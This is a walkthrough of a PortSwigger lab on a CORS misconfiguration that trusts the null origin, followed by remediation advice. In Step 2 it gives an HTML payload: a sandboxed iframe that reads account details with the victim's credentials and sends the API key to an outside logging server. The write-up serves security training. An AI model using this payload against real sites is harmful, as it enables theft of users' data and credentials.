# Lab: CORS Vulnerability with Trusted Null Origin

**Category:** Cross-Origin Resource Sharing (CORS)
**Difficulty:** Apprentice
**Lab link:** [CORS vulnerability with trusted null origin](https://portswigger.net/web-security/cors/lab-null-origin-whitelisted-attack)

## Overview

The application's CORS policy whitelists the `null` origin. Browsers send `Origin: null` for requests from sandboxed iframes (using `data:` or `sandbox` attribute without `allow-same-origin`). This lets an attacker host an exploit that generates a `null` origin, bypassing the intended origin restriction.

## Key Concepts

- **Null origin:** Browsers send `Origin: null` for cross-origin requests from sandboxed iframes, `data:` URL frames, and `file://` pages.
- **Sandboxed iframe trick:** A `<iframe sandbox="allow-scripts" src="data:text/html,...">` executes JavaScript with `Origin: null`, which the server accepts.
- **Credentialed + null:** The server responds with `Access-Control-Allow-Origin: null` and `Access-Control-Allow-Credentials: true`, allowing the read.

## Exploit Flow

### Step 1 — Identify the misconfiguration

Send a request to `/accountDetails` with `Origin: null`. The server responds:
```
Access-Control-Allow-Origin: null
Access-Control-Allow-Credentials: true
```

### Step 2 — Host an exploit using a sandboxed iframe

The exploit must generate `Origin: null` — a sandboxed iframe with a `data:` URL does this:

```html
<iframe sandbox="allow-scripts allow-top-navigation allow-forms"
  src="data:text/html,<script>
    var req = new XMLHttpRequest();
    req.onload = function() {
      location = 'https://exploit-server.net/log?key=' + encodeURIComponent(this.responseText);
    };
    req.open('GET', 'https://LAB-ID.web-security-academy.net/accountDetails', true);
    req.withCredentials = true;
    req.send();
  </script>">
</iframe>
```

### Step 3 — Deliver to victim and read the API key

Deliver → check access log → submit API key → lab solved.

## Remediation

- Never trust `null` as a valid origin in production.
- Treat `null` the same as any untrusted origin — deny or ignore it.
- Avoid whitelisting origins based on special values; use explicit verified domain names only.

## Key Takeaways

- `null` is a legitimate browser-generated origin, not a placeholder — it must be treated as untrusted.
- Sandboxed iframes are a reliable way to generate `Origin: null` in exploit payloads.
- Always test CORS policies with `Origin: null` as well as standard attacker domains.
